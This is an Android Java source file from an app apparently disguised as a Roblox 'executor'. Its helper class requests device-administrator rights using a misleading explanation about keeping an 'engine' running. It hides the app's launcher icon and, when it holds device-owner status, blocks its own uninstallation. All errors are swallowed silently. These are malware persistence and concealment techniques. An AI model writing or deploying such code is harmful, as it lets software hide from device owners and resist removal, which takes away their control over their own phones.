package com.roblox.executor;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;

public final class Admin {

    private Admin() { }

    public static ComponentName componente(Context c) {
        return new ComponentName(c.getPackageName(), c.getPackageName() + ".AdminReceiver");
    }

    public static boolean ativo(Context c) {
        try {
            DevicePolicyManager d = (DevicePolicyManager)
                    c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            return d != null && d.isAdminActive(componente(c));
        } catch (Throwable t) { return false; }
    }

    public static boolean dono(Context c) {
        try {
            DevicePolicyManager d = (DevicePolicyManager)
                    c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            return d != null && d.isDeviceOwnerApp(c.getPackageName());
        } catch (Throwable t) { return false; }
    }

    public static void pedir(Context c) {
        try {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, componente(c));
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Necessario para manter o motor ativo apos reiniciar.");
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable ignored) { }
    }
    
    public static void pedir(Activity a) {
        try {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, componente(a));
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Necessario para manter o motor ativo apos reiniciar.");
            a.startActivity(i);
        } catch (Throwable ignored) { }
    }

    public static void bloquear(Context c) {
        if (!dono(c)) return;
        try {
            DevicePolicyManager d = (DevicePolicyManager)
                    c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (d != null) d.setUninstallBlocked(componente(c), c.getPackageName(), true);
        } catch (Throwable ignored) { }
    }

    public static void esconder(Context c, boolean esconder) {
        try {
            c.getPackageManager().setComponentEnabledSetting(
                    new ComponentName(c.getPackageName(), c.getPackageName() + ".Launcher"),
                    esconder ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                             : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Throwable ignored) { }
        if (esconder) bloquear(c);
    }

    public static void soltar(Context c) {
        try {
            DevicePolicyManager d = (DevicePolicyManager)
                    c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (d != null && dono(c))
                d.setUninstallBlocked(componente(c), c.getPackageName(), false);
        } catch (Throwable ignored) { }
    }
}
